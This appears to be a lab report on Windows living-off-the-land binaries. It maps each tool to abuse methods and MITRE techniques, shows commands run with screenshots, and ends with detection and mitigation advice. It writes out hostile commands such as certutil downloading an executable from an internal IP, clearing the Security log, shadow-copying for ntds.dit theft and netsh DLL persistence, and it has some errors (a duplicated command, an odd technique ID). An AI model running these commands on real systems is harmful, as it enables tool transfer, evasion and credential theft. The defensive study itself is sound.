## Executive Summary

LOLBins (Living off the Land Binaries) are applications and tools built into Windows that attackers can use for unintended or malicious purposes. They are important to be aware of because a wide range of threat actors utilize them, and specific measures must be taken to protect against them, as traditional anti-malware or logging tools might overlook them, as they are legitimate programs that are used commonly in routine administration tasks. As stated, a wide range of threat actors use LOLBins, but the most prevalent groups that utilize them are nation-state actors. LOLBins are extremely useful in scenarios where the threat actor may want to stay hidden for extended periods of time, as they are harder to detect than traditional malware or exploitation tools.

## LOLBin Documentation
| Binary | Legitimate Purpose | Abuse Method | MITRE ATT&CK ID |
| -------- | -------- | -------- | -------- |
| `C:\Windows\System32\wbem\wmic.exe` | WMIC is used as a command line interface to use WMI (Windows Management Instrumentation). WMI can be used to query system info, manage processes, and other such local or remote administration tasks. | Attackers can use WMIC for both reconnaissance and execution, such as by querying system information or using it to start processes. | [T1047](https://attack.mitre.org/techniques/T1047/) |
| `C:\Windows\System32\cmd.exe` | cmd is used for a wide range of legitimate administration tasks, as it is one of the main ways to execute commands on Windows. | Attackers can use cmd in many of the same ways as legitimate users. It can be used to execute other commands or programs that might be useful to the attacker. | [T1059](https://attack.mitre.org/techniques/T1059/)/[T1059.003](https://attack.mitre.org/versions/v13/techniques/T1059/003/) |
| `C:\Windows\System32\ntdsutil.exe` | ntdsutil is used to manage and troubleshoot AD DS. It can be used to create AD snapshots, repair ntds.dit, and more. | Attackers will generally use ntdsutil to make a copy of ntds.dit and the SYSTEM registry hive. This file includes usernames and password hashes for all domain users, which can be exfiltrated and cracked offline. | [T1003.003](https://attack.mitre.org/techniques/T1003/003/) |
| `C:\Windows\System32\netsh.exe` | netsh is used by legitimate users to configure network and firewall settings. | Attackers will commonly use netsh to add a netsh helper dll, which will execute whenever Netsh.exe is executed. netsh can also be used to create internal proxies to avoid firewall rules.| [T1546.007](https://attack.mitre.org/techniques/T1546/007/) |
| `C:\Windows\System32\tasklist.exe` | tasklist is used to list all running processes. This can be used for troubleshooting, as well as ensuring that only allowed processes are running. | Attackers can use tasklist to discover the applications running on the system, which can help them better tailor their techniques to the environment. | [T1057](https://attack.mitre.org/techniques/T1057) |
| `C:\Windows\System32\net.exe` | net user/group/use are used for managing local and domain accounts and groups. | Attackers can use net to enumerate accounts, groups, and shares. It can also be used to add new users to the system or add users to groups. | [T1087](https://attack.mitre.org/techniques/T1087)/[T1087.001](https://attack.mitre.org/techniques/T1087/001)/[T1087.002](https://attack.mitre.org/techniques/T1087/002) and [T1069](https://attack.mitre.org/techniques/T1069)/[T1069.001](https://attack.mitre.org/techniques/T1069/001)/[T1069.002](https://attack.mitre.org/techniques/T1069/002) |
| `C:\Windows\System32\systeminfo.exe` | systeminfo is used to view information about the OS/hardware of the system. | Attackers can use systeminfo to profile the system, allowing them to tailor their techniques to the exact environment. | [T1082](https://attack.mitre.org/techniques/T1082) |
| `C:\Windows\System32\vssadmin.exe` | vssadmin is used to manage volume shadow copies for backup purposes. | Attackers often use it to make shadow copies of the system drive, which allows them to bypass the file locks on ntds.dit and the SYSTEM registry hive, which they can then dump with ntdsutil. | [T1006](https://attack.mitre.org/techniques/T1006) | 
| `C:\Windows\System32\certutil.exe` | certutil is used to manage certificates. | Attackers often use it to download files with the -urlcache flag, as it can download arbitrary files from a url. | [T1105](https://attack.mitre.org/techniques/T1105/) | 
| `C:\Windows\System32\ping.exe` | ping is used in basic troubleshooting to test connectivity between systems or networks. | Attackers can use ping to test connectivity to the internet and to systems before they attempt lateral movement or connection to a C2 server. | [T1016](https://attack.mitre.org/techniques/T1016/) | 
| `C:\Windows\System32\whoami.exe` | whoami shows the current user identity, which can be used for basic troubleshooting processes. | Attackers can use whoami to identify the user they are logged in as. This can confirm escalation, or determine what actions can be taken based on the current user. | [T1033](https://attack.mitre.org/techniques/T1033/) | 
| `C:\Windows\System32\powershell.exe` | PowerShell is the main way legitimate users execute administrative or management commands. | Attackers can use PowerShell to execute commands locally or remotely, start processes, and much more. | [T1059.001](https://attack.mitre.org/techniques/T1059/001/) | 


## Execution Evidence

**Command:**

tasklist

**Screenshot:**  
<img width="664" height="389" alt="image" src="https://github.com/user-attachments/assets/ba4e6ef7-b612-4d4a-b767-bf53fdc47f9d" />

**What the Output Reveals to an Attacker:**

The output reveals all currently running processes. This will allow the attacker to tailor their attacks to the system. It also provides the PID for processes, which could be used to kill targeted processes.

**MITRE ATT&CK:** T1057 (Process Discovery)  

***

**Command:**

systeminfo

**Screenshot:**  
<img width="828" height="753" alt="image" src="https://github.com/user-attachments/assets/79b25e47-3c99-4e27-b513-c9aedd430e0f" />

**What the Output Reveals to an Attacker:**

The output shows a large amount of information about the hardware and OS of the system. Important fields include the OS version, the domain, and the installed hotfixes. The OS version and hotfixes are extremely valuable information, because they can be used to determine vulnerabilities specific to the OS version or hotfixes that were not installed, leaving unpatched vulnerabilities in the system.

**MITRE ATT&CK:** T1082 (System Information Discovery)

***

**Commands:**

net user / net localgroup

**Screenshot:**  
<img width="698" height="170" alt="image" src="https://github.com/user-attachments/assets/4a5ec268-f14d-45f1-97e0-3b797dbef414" />

<img width="404" height="449" alt="image" src="https://github.com/user-attachments/assets/cb0e3fc3-c20d-4f4f-81b9-9777915e2915" />


**What the Output Reveals to an Attacker:**
The first output shows each local (or domain, with the /domain switch) user account on the system, and the second output shows each local group on the system. An attacker can discover possible user accounts to target this way. The net localgroup command can also display the members of each group, which gives the attacker information about which accounts or groups would be most valuable to compromise. 

**MITRE ATT&CK:** T1087 (Account Discovery) / T1069 (Permission Groups Discovery)

***

**Command:**

netstat -ano

**Screenshot:**  
<img width="666" height="667" alt="image" src="https://github.com/user-attachments/assets/792cca0e-2afb-4624-aa7d-07863ef80e0d" />


**What the Output Reveals to an Attacker:**
The output shows what ports are open on the system, and what connections are active. It also shows the PID of each connection or port, which can help identify vulnerable ports or services running on the system. For example, this system has port 135 open, which is used for the RPC Endpoint Mapper. An attacker could use this information and target that port with exploits designed for the RPC service.

**MITRE ATT&CK:** T1049 (System Network Connections Discovery)

***

**Command:**

whoami /all

**Screenshot:**  
<img width="1076" height="751" alt="image" src="https://github.com/user-attachments/assets/a9e8142c-5922-4396-b3ed-86f7dc074ac8" />


**What the Output Reveals to an Attacker:**
The output shows that we are currently logged in as champuser, all of champuser's groups, and the privilege list for champuser. champuser is a member of the Administrators group, which allows an attacker elevated privileges if they have compromised the account.

**MITRE ATT&CK:** T1033 (System Owner/User Discovery)


***

**Command:**

query user

**Screenshot:**  
<img width="731" height="88" alt="image" src="https://github.com/user-attachments/assets/3e78ab7f-1379-4889-9af3-f49fc0c813a3" />


**What the Output Reveals to an Attacker:**
The output shows all active sessions on the system, including the username, session name, logon time, and ID. In this screenshot, the only session belongs to champuser. However, if there was an active session with the username of a known administrator account that had a session name that indicated it was an RDP connection, that would provide the attacker with a good target session to attempt to hijack, bypassing MFA and the need to gather credentials.  

**MITRE ATT&CK:** T1033 (System Owner/User Discovery)

***

**Command:**

vssadmin create shadow /for=C:

**Screenshot:**  
<img width="656" height="154" alt="image" src="https://github.com/user-attachments/assets/0b889fa9-afbc-45bc-84b5-75b2a21d2e6d" />
> Note: This command can only be run on Windows Server, so it could not be run on the Windows 10 VM. Instead, the screenshot shows the output of the vssadmin command to list the volumes eligible for a shadow copy to be made.


**What the Output Reveals to an Attacker:**
The output of `vssadmin create shadow /for=C:` shows the ID and name of the created shadow copy. This output itself does not give much information, but the command has created a shadow copy of the C: drive. When run on a DC, this copy will include ntds.dit and the SYSTEM hive. This copy can then be exfiltrated for offline cracking of the password hashes stored in ntds.dit.

**MITRE ATT&CK:** T1006 (Direct Volume Access)

***

**Command:**

nltest /domain_trusts

**Screenshot:**  
<img width="685" height="71" alt="image" src="https://github.com/user-attachments/assets/4568cb3f-7a33-460a-a2dc-0e1075a8cf49" />


**What the Output Reveals to an Attacker:**
The output of the command shows all trusted domains on the system. In this case, the output shows that our system cannot find the remote server. This shows that the system is not joined to a domain, which would be useful information for an attacker.

**MITRE ATT&CK:** T1482 (Domain Trust Discovery)

**Command:**

certutil -urlcache -f http://10.0.17.24:8001/missing.exe C:\temp\file.exe

**Screenshot:**  
<img width="844" height="67" alt="image" src="https://github.com/user-attachments/assets/a990bced-2a83-4210-a2d2-901072295c7c" />

<img width="450" height="206" alt="image" src="https://github.com/user-attachments/assets/62345fb0-ebd6-442d-bc0b-f4a00b28a470" />

**Why this command evades detection:**
certutil.exe is digitally signed by Microsoft, and is often used for legitimate purposes, meaning that it looks like legitimate traffic, even when an attacker is using it.

**MITRE ATT&CK:** T1105 (Ingress Tool Transfer)

***

**Command:**

wevtutil cl Security

**Screenshot:**  
<img width="365" height="37" alt="image" src="https://github.com/user-attachments/assets/4754dc42-5301-4092-a9df-b35734a0f978" />


<img width="612" height="407" alt="image" src="https://github.com/user-attachments/assets/174499c5-c663-4978-b312-364e02fb7a21" />


**Why this command evades detection:**
This command deletes all events from the system's Security log. This evades detection by removing logs that could potentially alert the target of a cyber attack.

**MITRE ATT&CK:** T1685.001 (Disable or Modify Tools: Disable or Modify Windows Event Log)

***

**Command:**

wmic process call create "..."

**Screenshot:**  
<img width="637" height="216" alt="image" src="https://github.com/user-attachments/assets/626f4860-b4f4-4f58-b4ca-1619dcacc0c7" />


**Why this command evades detection:**
By using wmic to execute commands, the processes are created by WmiPrvSE.exe, which looks like a legitimate administrative process. wmic can also use the /node switch for remote execution, but I don't have access to another Windows machine to showcase that.

**MITRE ATT&CK:** T1047 (Windows Management Instrumentation)

***

**Command:**

netsh add helper C:\windows\system32\file.dll

**Screenshot:**  
<img width="707" height="76" alt="image" src="https://github.com/user-attachments/assets/10555fbc-80d4-4663-94e1-0e870e4806b4" />
> The screenshot shows that the DLLs are loaded every time netsh is executed. The DLLs added to be helpers are not built specifically to be helper DLLs, so they fail to load, but this shows that if a proper DLL was crafted, it would succesfully load each time netsh is executed.

**Why this command evades detection:**
This command allows an attacker to evade detection, by using netsh as an avenue to achieve persistence. The malicious DLL will be loaded every time netsh is run, which looks like legitimate routine activity.

**MITRE ATT&CK:** T1546.007 (Event Triggered Execution: Netsh Helper DLL)

***

**Command:**

netsh add helper C:\windows\system32\file.dll

**Screenshot:**  
<img width="650" height="28" alt="image" src="https://github.com/user-attachments/assets/d6d56fdd-ce3e-43b9-996f-805cfd5a2c25" />
> Unfortunately, I do not have access to a Windows Server VM that is a DC, so this command cannot be successfully run. On a DC, it would load an arbitrary DLL that would be run when the DNS service is started.

**Why this command evades detection:**
This command allows for execution of a malicious DLL file, executed by the DNS service, which is a trusted service that will likely not be detected as malicious.

**MITRE ATT&CK:** T1574.001 (Hijack Execution Flow: DLL)

***

**Command:**

start-process -FilePath "C:\temp\missing.exe" -windowstyle hidden

**Screenshot:**  
<img width="684" height="34" alt="image" src="https://github.com/user-attachments/assets/437bd123-a23c-4fd1-85a1-204b0dd44525" />

**Why this command evades detection:**
This PowerShell command starts an arbitrary process with the window hidden, meaning it won't show up on the screen. This will prevent it from being visually detected as it is run. 

**MITRE ATT&CK:** T1564 (Hide Artifacts)

## Detection Recommendations

Detecting malicious use of LOLBins can be difficult, as they are also used legitimately. Some of the most important steps to take are enabling WMI tracing (which is off by default), forwarded logging, to ensure logs can still be accessed if an attacker deletes them from the local system, and a logging/detection solution such as sysmon. There are many pre-built configuration files for sysmon built to detect malicious LOLBin use, so utilizing them is extremely useful.

Some important event IDs to look out for are:

* `325, 327` - Events related to the access or detachment of ntds.dit, which could indicate that an attacker is attempting to copy and exfiltrate it.
* `4688` - New process creation, includes the name and relevant info of the process that was started.
* `1102` - Audit logs were deleted. This indicates an attacker, as there are few legitimate reasons to clear logs.

## Mitigation Recommendations

Mitigation can be difficult for LOLBins, as they cannot easily be disallowed entirely from being executed, since they are necessary for legitimate administration. For some, such as certutil, it could be effective to block specific functions that are commonly exploited by rarely used legitimately, like -cacheurl. As always, it is extremely important to ensure the principle of least privilege, so that attackers cannot easily perform privilege escalation or use unauthorized tools. Most basic users don't need access to administrative tools, so denying them access to many LOLBins will allow administrators to perform their duties while blocking compromised non-privileged accounts from utilizing them.




